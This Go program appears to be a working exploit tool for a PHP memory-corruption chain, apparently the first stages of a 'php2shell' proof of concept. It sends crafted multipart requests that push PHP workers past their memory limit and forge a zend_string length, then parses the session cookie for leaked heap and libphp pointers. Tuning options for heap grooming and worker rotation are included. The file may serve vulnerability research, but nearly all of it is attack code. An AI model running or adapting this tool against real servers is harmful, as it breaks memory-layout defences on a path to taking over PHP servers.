// Command dgwspoc sends the php2shell PoC's exact stage-1 request pair
// (1001 tiny fields plus one OOM field, then the session-initialising field
// set with the forged zend_string header) and reports the session cookie the
// worker hands back. A cookie longer than the posted SID means the forged
// length took effect and the leak is live.
package main

import (
	"bufio"
	"bytes"
	"compress/gzip"
	"crypto/tls"
	"encoding/binary"
	"flag"
	"fmt"
	"io"
	"net"
	"net/http"
	"os"
	"strings"
	"time"
)

// encBody optionally gzips the multipart body and returns the matching
// Content-Encoding header. Apache's mod_deflate inflates the body, so a small
// upload still becomes a huge POST field inside PHP.
func encBody(c config, body string) (string, string) {
	if !c.gz {
		return body, ""
	}
	var buf bytes.Buffer
	zw := gzip.NewWriter(&buf)
	if _, err := zw.Write([]byte(body)); err != nil {
		return body, ""
	}
	if err := zw.Close(); err != nil {
		return body, ""
	}
	return buf.String(), "Content-Encoding: gzip\r\n"
}

type part struct {
	name     string
	filename string // non-empty makes this a file part
	data     []byte
}

type config struct {
	host     string
	port     int
	plain    bool
	path     string
	timeout  time.Duration
	hugeMB   int
	stage1N  int
	sid      string
	forgeLen uint64
	forgeOff int
	forgeAt  int // field name of the forged part
	forgeLen79 int
	retries  int
	dump     string
	dumpA    string
	verbose  bool
	hex      bool
	bcount   int
	flen     int
	afields      int
	rotFields    int
	rotVal       int
	rotate       bool
	aval         int
	afile        int
	asid         string
	sidhdr       string
	asidhdr      string
	baFirst      bool
	acount   int
	forgepos int
	progPos  int
	progVal  string
	sidPos   int
	namePad  int
	forgeName bool
	ka         bool
	aProgPos int
	ncookies int
	cookielen int
	gCount   int
	gLen     int
	query    string
	ace      string
	gz       bool
	dumpDir  string
	stage    int
	s2n      int
	s2t      int
	s2v      int
	s2fields int
	s2aval   int
}

func buildMultipart(parts []part, boundary string) string {
	var b strings.Builder
	for _, p := range parts {
		b.WriteString("--" + boundary + "\r\n")
		if p.filename != "" {
			b.WriteString(fmt.Sprintf("Content-Disposition: form-data; name=\"%s\"; filename=\"%s\"\r\n", p.name, p.filename))
			b.WriteString("Content-Type: application/octet-stream\r\n\r\n")
		} else {
			b.WriteString(fmt.Sprintf("Content-Disposition: form-data; name=\"%s\"\r\n\r\n", p.name))
		}
		b.Write(p.data)
		b.WriteString("\r\n")
	}
	b.WriteString("--" + boundary + "--\r\n")
	return b.String()
}

// buildRotate mirrors Exploit.rotate: 1001 3000-byte fields push the worker
// past memory_limit so it aborts after sending its headers, and the short
// second request walks the corrupted heap during pre-RINIT cleanup. Together
// they make prefork fork a virgin child, whose heap has never seen a session.
func buildRotate(c config) string {
	v := strings.Repeat("V", c.rotVal)
	parts := make([]part, 0, c.rotFields+4)
	for i := 0; i < c.rotFields; i++ {
		parts = append(parts, part{name: fmt.Sprintf("f%04d", i)[:5], data: []byte(v)})
	}
	parts = append(parts,
		part{name: "PHPSESSID", data: []byte("\x00")},
		part{name: "PHP_SESSION_UPLOAD_PROGRESS", data: []byte(c.progVal)},
		part{name: "f", filename: "a.txt", data: []byte(strings.Repeat("A", c.afile))},
		part{name: "big", data: []byte(strings.Repeat("B", c.hugeMB*1024*1024))},
	)
	return buildMultipart(parts, strings.Repeat("S", 17))
}

// buildRotateB is the second half of the rotation: the session fields with no
// file part, on its own boundary.
func buildRotateB(c config) string {
	return buildMultipart([]part{
		{name: "PHPSESSID", data: []byte(c.sid)},
		{name: "PHP_SESSION_UPLOAD_PROGRESS", data: []byte(c.progVal)},
	}, "BNDRY12345")
}

// buildA mirrors Exploit.rotate/stage1's priming request: 1001 one-byte
// fields to exhaust max_input_vars, the session fields, a file part and one
// oversized field that pushes the worker over memory_limit.
func buildA(c config) string {
	if c.stage == 2 {
		// The PoC's stage-2 priming request: 1001 five-character names with
		// 39-byte values, which lays out the HashTable page it later leaks.
		parts := make([]part, 0, c.s2fields+4)
		v := strings.Repeat("x", c.s2aval)
		for i := 0; i < c.s2fields; i++ {
			parts = append(parts, part{name: fmt.Sprintf("f%04d", i)[:5], data: []byte(v)})
		}
		parts = append(parts,
			part{name: "PHPSESSID", data: []byte(c.asid)},
			part{name: "PHP_SESSION_UPLOAD_PROGRESS",	data: []byte(c.progVal)},
			part{name: "f", filename: "a.txt", data: []byte(strings.Repeat("A", c.afile))},
			part{name: "big", data: []byte(strings.Repeat("B", c.hugeMB*1024*1024))},
		)
		return buildMultipart(parts, strings.Repeat("S", 17))
	}
	parts := make([]part, 0, c.afields+4)
	for i := 0; i < c.afields; i++ {
		parts = append(parts, part{name: fmt.Sprintf("p%04d", i), data: []byte(strings.Repeat("x", c.aval))})
	}
	prog := part{name: "PHP_SESSION_UPLOAD_PROGRESS",	data: []byte(c.progVal)}
	k := c.aProgPos
	if k < 0 {
		k = 0
	}
	if k > len(parts) {
		k = len(parts)
	}
	head := append([]part{}, parts[:k]...)
	tail := append([]part{}, parts[k:]...)
	sess := part{name: "PHPSESSID", data: []byte(c.asid)}
	parts = append(head, sess, prog)
	parts = append(parts, tail...)
	parts = append(parts,
		part{name: "f", filename: "a.txt", data: []byte(strings.Repeat("A", c.afile))},
		part{name: "big", data: []byte(strings.Repeat("B", c.hugeMB*1024*1024))},
	)
	return buildMultipart(parts, strings.Repeat("S", 17))
}

// buildB mirrors the PoC's leaking request: the session fields first (the
// PHPSESSID value is the string whose header gets forged), stage1N filler
// fields with numeric names, then the forged zend_string.
func buildB(c config) string {
	if c.stage == 2 {
		// The PoC's stage-2 leaking request: 983 array-group fields, the
		// stage2T group repeated stage2V times, and no forged part at all.
		parts := []part{
			{name: "PHPSESSID", data: []byte(c.sid)},
			{name: "PHP_SESSION_UPLOAD_PROGRESS",	data: []byte(c.progVal)},
		}
		v := strings.Repeat("x", c.s2v)
		for i := 0; i < c.s2n; i++ {
			cnt := 1
			if i == c.s2t {
				cnt = c.s2v
			}
			for j := 0; j < cnt; j++ {
				parts = append(parts, part{name: fmt.Sprintf("a%04d[%d]", i, j), data: []byte(v)})
			}
		}
		return buildMultipart(parts, strings.Repeat("B", 10))
	}
	parts := []part{
		{name: "PHPSESSID", data: []byte(c.sid)},
	}
	forge := []byte(strings.Repeat("A", c.forgeLen79))
	binary.LittleEndian.PutUint64(forge[c.forgeOff:c.forgeOff+8], c.forgeLen)
	if len(forge) > 0x18 {
		forge[0x18] = 'L'
	}
	forgePart := part{name: fmt.Sprintf("%d", c.forgeAt), data: forge}
	// -forgepos places the forged block among the fillers instead of at the
	// end, which moves it relative to the session id allocation.
	inserted := false
	fillerParts := make([]part, 0, c.stage1N)
	for j := 0; j < c.stage1N; j++ {
		if c.forgepos == j {
			fillerParts = append(fillerParts, forgePart)
			inserted = true
		}
		v := fmt.Sprintf("v%04d", j) + strings.Repeat("x", c.flen)
		if len(v) > c.flen {
			v = v[:c.flen]
		}
		fillerParts = append(fillerParts, part{name: fmt.Sprintf("%d", 1000+j) + strings.Repeat("n", c.namePad), data: []byte(v)})
	}
	if !inserted {
		fillerParts = append(fillerParts, forgePart)
	}
	if c.forgeName {
		// PHP frees each bucket's value and then its key, so the key of the
		// last part is the last chunk released at request end. Carrying the
		// forged header in a field name puts it on top of that list.
		fillerParts = append(fillerParts, part{name: string(forge), data: []byte("v")})
	}
	// The progress field is what starts the session, so its position in the
	// body fixes how many allocations happened before the id was allocated.
	prog := part{name: "PHP_SESSION_UPLOAD_PROGRESS", data: []byte(c.progVal)}
	lst := insertAt(fillerParts, prog, c.progPos)
	// The session-id field is the value PHP adopts as the session id string,
	// so its position sets its distance from the forged block.
	lst = insertAt(lst, part{name: "PHPSESSID", data: []byte(c.sid)}, c.sidPos)
	parts = lst
	return buildMultipart(parts, strings.Repeat("B", 10))
}

// insertAt returns s with p placed before index k, clamped to the ends.
func insertAt(s []part, p part, k int) []part {
	if k < 0 {
		k = 0
	}
	if k > len(s) {
		k = len(s)
	}
	out := make([]part, 0, len(s)+1)
	out = append(out, s[:k]...)
	out = append(out, p)
	return append(out, s[k:]...)
}

// kaPair sends A and then c.bcount B's over one connection, which pins them
// all to the same worker when the instance fronts several with round-robin.
// It returns the first B whose session cookie is not a plain fresh id.
func kaPair(c config) (string, string, int, error) {
	conn, err := dialC(c)
	if err != nil {
		return "", "", 0, err
	}
	defer conn.Close()
	rw := bufio.NewReadWriter(bufio.NewReader(conn), bufio.NewWriter(conn))
	if c.baFirst {
		bc := c
		bc.query = makeQuery(c)
		if _, err := sendReq(bc, conn, rw, buildB(bc), strings.Repeat("B", 10), extraCookies(bc), true); err != nil {
			return "", "", 0, fmt.Errorf("B-pre: %w", err)
		}
		time.Sleep(150 * time.Millisecond)
	}
	aResp, err := sendReq(c, conn, rw, buildA(c), strings.Repeat("S", 17), c.asidhdr, true)
	if err != nil {
		return "", "", 0, fmt.Errorf("A: %w", err)
	}
	for i := 1; i < c.acount; i++ {
		time.Sleep(200 * time.Millisecond)
		aResp, err = sendReq(c, conn, rw, buildA(c), strings.Repeat("S", 17), c.asidhdr, true)
		if err != nil {
			return aResp, "", 0, fmt.Errorf("A%d: %w", i+1, err)
		}
	}
	last := ""
	for k := 1; k <= c.bcount; k++ {
		time.Sleep(200 * time.Millisecond)
		bc := c
		bc.query = makeQuery(c)
		bResp, err := sendReq(bc, conn, rw, buildB(bc), strings.Repeat("B", 10), extraCookies(bc), true)
		if err != nil {
			return aResp, last, k, fmt.Errorf("B%d: %w", k, err)
		}
		last = bResp
		if cj := cookie(bResp); cj != "" && len(cj) != 32 && len(cj) != len(c.sid) {
			return aResp, bResp, k, nil
		}
	}
	return aResp, last, c.bcount, nil
}

func sendReq(c config, conn net.Conn, rw *bufio.ReadWriter, body, boundary, cookie string, keepalive bool) (string, error) {
	_ = conn.SetDeadline(time.Now().Add(c.timeout))
	ca := "close"
	if keepalive {
		ca = "keep-alive"
	}
	req := "POST " + c.path + c.query + " HTTP/1.1\r\nHost: " +
		net.JoinHostPort(c.host, fmt.Sprint(c.port)) + "\r\n"
	eb, ceHdr := encBody(c, body)
	if ceHdr != "" {
		req += ceHdr
	}
	if c.ace != "" {
		req += "Accept-Encoding: " + c.ace + "\r\n"
	}
	if cookie != "" {
		req += "Cookie: " + cookie + "\r\n"
	}
	req += "Content-Type: multipart/form-data; boundary=" + boundary +
		"\r\nContent-Length: " + fmt.Sprint(len(eb)) +
		"\r\nConnection: " + ca + "\r\n\r\n" + eb
	if _, err := rw.WriteString(req); err != nil {
		return "", err
	}
	if err := rw.Flush(); err != nil {
		return "", err
	}
	hr, err := http.ReadResponse(rw.Reader, &http.Request{Method: "POST"})
	if err != nil {
		return "", err
	}
	defer hr.Body.Close()
	b, err := io.ReadAll(io.LimitReader(hr.Body, 1<<24))
	if err != nil {
		return "", err
	}
	var sb strings.Builder
	sb.WriteString("HTTP/1.1 " + hr.Status + "\r\n")
	for k, vs := range hr.Header {
		for _, v := range vs {
			sb.WriteString(k + ": " + v + "\r\n")
		}
	}
	sb.WriteString("\r\n")
	sb.Write(b)
	return sb.String(), nil
}

func dialC(c config) (net.Conn, error) {
	addr := net.JoinHostPort(c.host, fmt.Sprint(c.port))
	if c.plain {
		return net.DialTimeout("tcp", addr, c.timeout)
	}
	return tls.Dial("tcp", addr, &tls.Config{InsecureSkipVerify: true})
}

// post sends one multipart body over a fresh connection and returns the raw
// response bytes.
func post(c config, body, boundary, cookie string) (string, error) {
	var conn net.Conn
	var err error
	conn, err = dialC(c)
	if err != nil {
		return "", err
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(c.timeout))
	req := "POST " + c.path + c.query + " HTTP/1.1\r\nHost: " +
		net.JoinHostPort(c.host, fmt.Sprint(c.port)) + "\r\n"
	if c.ace != "" {
		req += "Accept-Encoding: " + c.ace + "\r\n"
	}
	if cookie != "" {
		req += "Cookie: " + cookie + "\r\n"
	}
	req += "Content-Type: multipart/form-data; boundary=" + boundary +
		"\r\nContent-Length: " + fmt.Sprint(len(body)) +
		"\r\nConnection: close\r\n\r\n" + body
	if _, err := io.WriteString(conn, req); err != nil {
		return "", err
	}
	resp, err := io.ReadAll(io.LimitReader(conn, 1<<24))
	if err != nil && len(resp) == 0 {
		return "", err
	}
	return string(resp), nil
}

// cookie returns the raw Set-Cookie value, before URL decoding.
func cookie(resp string) string {
	i := strings.Index(resp, "Set-Cookie: PHPSESSID=")
	if i < 0 {
		return ""
	}
	rest := resp[i+len("Set-Cookie: PHPSESSID="):]
	if j := strings.IndexAny(rest, ";\r\n"); j >= 0 {
		return rest[:j]
	}
	return rest
}

// decodeCookie mirrors the PoC's parse_cookie: only %XX escapes are decoded.
func decodeCookie(s string) string {
	var b strings.Builder
	for i := 0; i < len(s); i++ {
		if s[i] == '%' && i+2 < len(s) {
			hi, ok1 := unhex(s[i+1])
			lo, ok2 := unhex(s[i+2])
			if ok1 && ok2 {
				b.WriteByte(hi<<4 | lo)
				i += 2
				continue
			}
		}
		b.WriteByte(s[i])
	}
	return b.String()
}

func unhex(c byte) (byte, bool) {
	switch {
	case c >= '0' && c <= '9':
		return c - '0', true
	case c >= 'a' && c <= 'f':
		return c - 'a' + 10, true
	case c >= 'A' && c <= 'F':
		return c - 'A' + 10, true
	}
	return 0, false
}

// analyzeCookie applies the PoC's stage-1 acceptance test
// (chunk_base_from_cookie): the decoded cookie must be long and hold at least 8
// little-endian words in the heap range sharing one 2 MiB-aligned mode.
func analyzeCookie(cj string) (decoded string, ptrs int, mode uint64) {
	decoded = decodeCookie(cj)
	if len(decoded) < 1000 {
		return
	}
	modes := map[uint64]int{}
	for i := 0; i+8 <= len(decoded); i += 8 {
		v := binary.LittleEndian.Uint64([]byte(decoded[i:]))
		if v >= 0x7F0000000000 && v < 0x800000000000 {
			modes[v>>21]++
		}
	}
	for m, n := range modes {
		if n > ptrs {
			ptrs, mode = n, m
		}
	}
	return
}

// hitPath encodes this run's knobs in the filename so a hit found by a long
// sweep can be replayed exactly.
func hitPath(c config, tag string) string {
	return fmt.Sprintf("%s/hit-%s-n%d-hm%d-sl%d-fl%d-fs%d-fo%d-fp%d-fn%d-ac%d-bc%d-gc%d-ka%d-%d.resp",
		c.dumpDir, tag, c.stage1N, c.hugeMB, len(c.sid), c.forgeLen,
		c.forgeLen79, c.forgeOff, c.forgepos, b2i(c.forgeName), c.acount,
		c.bcount, c.gCount, b2i(c.ka), time.Now().UnixNano())
}

func b2i(b bool) int {
	if b {
		return 1
	}
	return 0
}

// saveHit persists a promising response so its bytes can be analysed offline.
func saveHit(c config, resp, tag string) {
	if c.dumpDir == "" {
		return
	}
	if err := os.MkdirAll(c.dumpDir, 0o755); err != nil {
		fmt.Printf("mkdir %s: %v\n", c.dumpDir, err)
		return
	}
	path := hitPath(c, tag)
	if err := os.WriteFile(path, []byte(resp), 0o644); err != nil {
		fmt.Printf("save %s: %v\n", path, err)
		return
	}
	fmt.Printf("saved %s\n", path)
}

// extraCookies builds the trailing cookies on B. Each extra cookie is its own
// zend_string in the cookie hash, so the count perturbs which chunk PS(id) reuses.
// makeQuery builds B's query string. GET fields are parsed before POST fields
// (variables_order "GPC"), so each one consumes an allocation of the chosen
// size ahead of the session id and shifts which arena chunk the id lands on.
func makeQuery(c config) string {
	if c.gCount <= 0 {
		return ""
	}
	parts := make([]string, 0, c.gCount)
	for i := 0; i < c.gCount; i++ {
		parts = append(parts, fmt.Sprintf("g%d=%s", i, strings.Repeat("G", c.gLen)))
	}
	return "?" + strings.Join(parts, "&")
}

func extraCookies(c config) string {
	parts := make([]string, 0, c.ncookies+1)
	if c.sidhdr != "" {
		parts = append(parts, "PHPSESSID="+c.sidhdr)
	}
	for i := 0; i < c.ncookies; i++ {
		parts = append(parts, fmt.Sprintf("o%d=%s", i, strings.Repeat("B", c.cookielen)))
	}
	return strings.Join(parts, "; ")
}

func main() {
	c := config{}
	flag.StringVar(&c.host, "host", "127.0.0.1", "target host")
	flag.IntVar(&c.port, "port", 8088, "target port")
	flag.BoolVar(&c.plain, "plain", false, "plain HTTP instead of TLS")
	flag.StringVar(&c.path, "path", "/index.php", "request path")
	flag.DurationVar(&c.timeout, "timeout", 120*time.Second, "per-request timeout")
	flag.IntVar(&c.hugeMB, "huge-mb", 12, "size of the OOM field in MiB")
	flag.IntVar(&c.stage1N, "stage1-n", 841, "B: filler field count")
	flag.StringVar(&c.sid, "sid", "attacksessionid0001", "B: posted PHPSESSID value")
	flag.Uint64Var(&c.forgeLen, "forge-len", 0x1000, "forged zend_string length")
	flag.IntVar(&c.forgeOff, "forge-off", 0x10, "offset of the forged length")
	flag.IntVar(&c.forgeAt, "forge-at", 1999, "B: field name of the forged part")
	flag.IntVar(&c.forgeLen79, "forge-size", 79, "B: forged part value length")
	flag.IntVar(&c.retries, "retries", 3, "A/B pairs to try")
	flag.StringVar(&c.dump, "dump", "", "write the last response here")
	verbose := flag.Bool("v", false, "print the leaked cookie")
	flag.BoolVar(&c.hex, "hex", false, "print the cookie bytes as hex")
	flag.StringVar(&c.dumpA, "dumpA", "", "write the last A response here")
	flag.StringVar(&c.dumpDir, "dumpdir", "", "on a long cookie, save the B response here with the knobs in the filename")
	flag.StringVar(&c.ace, "ace", "", "Accept-Encoding header on both requests (identity, gzip, ...)")
	flag.BoolVar(&c.gz, "gz", false, "gzip the multipart body and send Content-Encoding: gzip")
	flag.IntVar(&c.ncookies, "ncookies", 0, "extra cookies to send alongside PHPSESSID on B")
	flag.IntVar(&c.cookielen, "cookielen", 10, "length of each extra cookie value on B")
	flag.IntVar(&c.gCount, "gcount", 0, "GET fields to send on B (parsed before POST)")
	flag.IntVar(&c.gLen, "glen", 32, "length of each GET field value on B")
	flag.IntVar(&c.bcount, "bcount", 1, "B requests to send after each A")
	flag.IntVar(&c.flen, "flen", 48, "filler value length in B")
	flag.IntVar(&c.afields, "afields", 1001, "number of pNNNN fields in A")
	flag.BoolVar(&c.rotate, "rotate", false, "abort the worker and let prefork fork a virgin child before each attempt")
	flag.IntVar(&c.rotFields, "rotfields", 1001, "rotation request: field count")
	flag.IntVar(&c.rotVal, "rotval", 3000, "rotation request: field value length")
	flag.IntVar(&c.aval, "aval", 1, "A field value length")
	flag.IntVar(&c.afile, "afile", 64, "A uploaded file part size")
	flag.IntVar(&c.acount, "acount", 1, "A priming requests to send before B")
	flag.StringVar(&c.asid, "asid", "\x00", "A's PHPSESSID field value (previous cookie length)")
	flag.StringVar(&c.sidhdr, "sidhdr", "", "Cookie: PHPSESSID header value on B")
	flag.StringVar(&c.asidhdr, "asidhdr", "", "Cookie: PHPSESSID header value on A")
	flag.BoolVar(&c.baFirst, "ba", false, "send a B request before the A priming requests")
	flag.IntVar(&c.stage, "stage", 1, "PoC stage shape to send: 1 chunk leak, 2 libphp leak")
	flag.IntVar(&c.s2n, "s2n", 983, "stage 2 group count")
	flag.IntVar(&c.s2t, "s2t", 406, "stage 2 group index repeated stage2V times")
	flag.IntVar(&c.s2v, "s2v", 16, "stage 2 repeat count and value length")
	flag.IntVar(&c.s2fields, "s2fields", 1001, "stage 2 A field count")
	flag.IntVar(&c.s2aval, "s2aval", 39, "stage 2 A field value length")
	flag.IntVar(&c.forgepos, "forgepos", -1, "insert the forged part before filler k instead of last")
	flag.IntVar(&c.progPos, "progpos", 0, "B: insert the session-progress field before filler k (0 = first, as the PoC does)")
	flag.StringVar(&c.progVal, "progval", "pwn", "value of the PHP_SESSION_UPLOAD_PROGRESS field in A and B")
	flag.IntVar(&c.sidPos, "sidpos", 0, "B: place the PHPSESSID field before filler k (0 = first, as the PoC does)")
	flag.IntVar(&c.namePad, "namepad", 0, "B: append this many padding characters to every filler field name")
	flag.BoolVar(&c.forgeName, "forgename", false, "B: also carry the forged block in a trailing field name")
	flag.IntVar(&c.aProgPos, "aprogpos", 1003, "A: insert the session-progress field before filler k (1003 = after PHPSESSID, as the PoC does; 0 = first)")
	emit := flag.String("emit", "", "write the A and B bodies to <prefix>.A and <prefix>.B and exit")
	ka := flag.Bool("ka", false, "send A and B on one connection (same worker behind round-robin)")
	flag.Parse()
	c.verbose = *verbose
	c.ka = *ka
	if *emit != "" {
		_ = os.WriteFile(*emit+".A", []byte(buildA(c)), 0o644)
		_ = os.WriteFile(*emit+".B", []byte(buildB(c)), 0o644)
		_ = os.WriteFile(*emit+".rotA", []byte(buildRotate(c)), 0o644)
		_ = os.WriteFile(*emit+".rotB", []byte(buildRotateB(c)), 0o644)
		return
	}

	for attempt := 1; attempt <= c.retries; attempt++ {
		if c.rotate {
			if _, err := post(c, buildRotate(c), strings.Repeat("S", 17), c.asidhdr); err != nil {
				fmt.Printf("attempt %d: rotate: %v\n", attempt, err)
			}
			time.Sleep(300 * time.Millisecond)
			rc := c
			rc.query = makeQuery(c)
			if _, err := post(rc, buildRotateB(c), "BNDRY12345", c.sidhdr); err != nil {
				fmt.Printf("attempt %d: rotate2: %v\n", attempt, err)
			}
			time.Sleep(500 * time.Millisecond)
		}
		if c.baFirst && !*ka {
			bc := c
			bc.query = makeQuery(c)
			if _, err := post(bc, buildB(bc), strings.Repeat("B", 10), extraCookies(bc)); err != nil {
				fmt.Printf("attempt %d: B-pre: %v\n", attempt, err)
			}
			time.Sleep(150 * time.Millisecond)
		}
		if *ka {
			bc := c
			bc.query = makeQuery(c)
			aResp, resp, idx, err := kaPair(bc)
			if err != nil {
				fmt.Printf("attempt %d ka(b%d): %v\n", attempt, idx, err)
				continue
			}
			if c.dumpA != "" {
				_ = os.WriteFile(c.dumpA, []byte(aResp), 0o644)
			}
			if c.dump != "" {
				_ = os.WriteFile(c.dump, []byte(resp), 0o644)
			}
			cj := cookie(resp)
			status := strings.SplitN(resp, "\r\n", 2)[0]
			dec, ptrs, mode := analyzeCookie(cj)
			fmt.Printf("attempt %d ka/b%d: %s bytes=%d cookie=%d decoded=%d ptrs=%d\n",
				attempt, idx, status, len(resp), len(cj), len(dec), ptrs)
			if len(cj) != 32 && len(cj) != len(c.sid) && cj != "" {
				saveHit(c, resp, "ka")
				if c.verbose {
					fmt.Printf("cookie: %s\n", cj)
				}
				if ptrs >= 8 {
					fmt.Printf("LEAK mode=0x%x\n", mode<<21)
					return
				}
				fmt.Println("LONG")
			}
			continue
		}
		aResp := ""
		if c.acount > 0 {
			var err error
			aResp, err = post(c, buildA(c), strings.Repeat("S", 17), c.asidhdr)
			if err != nil {
				fmt.Printf("attempt %d: A: %v\n", attempt, err)
			} else if c.dumpA != "" {
				_ = os.WriteFile(c.dumpA, []byte(aResp), 0o644)
			}
			for ai := 1; ai < c.acount; ai++ {
				time.Sleep(200 * time.Millisecond)
				if aResp, err = post(c, buildA(c), strings.Repeat("S", 17), c.asidhdr); err != nil {
					fmt.Printf("attempt %d: A%d: %v\n", attempt, ai+1, err)
				} else if c.dumpA != "" {
					_ = os.WriteFile(c.dumpA, []byte(aResp), 0o644)
				}
			}
		}
		time.Sleep(200 * time.Millisecond)
		for k := 1; k <= c.bcount; k++ {
			bc := c
			bc.query = makeQuery(c)
			resp, err := post(bc, buildB(bc), strings.Repeat("B", 10), extraCookies(bc))
			if err != nil {
				fmt.Printf("attempt %d b%d: B: %v\n", attempt, k, err)
				continue
			}
			if c.dump != "" {
				_ = os.WriteFile(c.dump, []byte(resp), 0o644)
			}
			cj := cookie(resp)
			status := strings.SplitN(resp, "\r\n", 2)[0]
			fmt.Printf("attempt %d b%d: %s bytes=%d cookie=%d decoded=%d\n",
				attempt, k, status, len(resp), len(cj), len(strings.ReplaceAll(cj, "%", "")))
			if c.hex {
				fmt.Printf("hex: %x\n", cj)
			}
			if len(cj) != 32 && len(cj) != len(c.sid) && cj != "" {
				if c.verbose {
					fmt.Printf("cookie: %s\n", cj)
				}
				fmt.Println("LEAK")
				return
			}
		}
	}
}
